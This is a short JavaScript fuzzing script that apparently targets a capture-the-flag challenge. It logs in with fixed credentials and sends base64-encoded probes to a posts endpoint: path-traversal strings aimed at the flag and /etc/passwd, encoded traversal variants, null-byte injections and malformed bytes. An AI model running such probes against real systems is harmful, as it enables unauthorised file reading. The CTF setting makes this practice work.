import { login, posts, b64 } from './cli.mjs';

const u = await login('u6677', 'Passw0rd!');
const sid = u.sid;

const payloads = [
  'flag', 'FLAG', 'ISCTF', 'secret', 'admin', 'ADMIN', 'root', 'system',
  '1.0', '1.0.0', '0001', '1_0', '1-0', '1/0',
  '../flag', '../../flag', '../../../flag', '../../../../flag',
  '../../etc/passwd', '../../../etc/passwd', '/etc/passwd',
  '..%2f..%2fflag', '....//....//flag',
  'flag.txt', 'posts/1', '/flag', 'app.py', 'main.py',
  '%00', '\x00', '1\x00', '1\x00junk',
  '1,', ',1', '1 2', '1\t2',
  'True', 'False', 'None', 'null', 'undefined', 'NaN', 'Infinity',
  '0x10', '0b1', '0o7', '١', '１', '一',
  '2027', '2026', '2025',
  '1#', '#1',
];
for (const p of payloads) {
  const r = await posts(sid, b64(p));
  if (r.status !== 404) console.log(JSON.stringify(p), '->', r.status, r.text.slice(0, 200));
}
console.log('--- done; all others 404 ---');

// also test decoded values that are invalid utf8 via raw base64 of bytes
const raws = ['/w==', 'gA==', '//8=', 'AA=='];
for (const p of raws) {
  const r = await posts(sid, p);
  console.log('raw', p, '->', r.status, r.text.slice(0, 120));
}
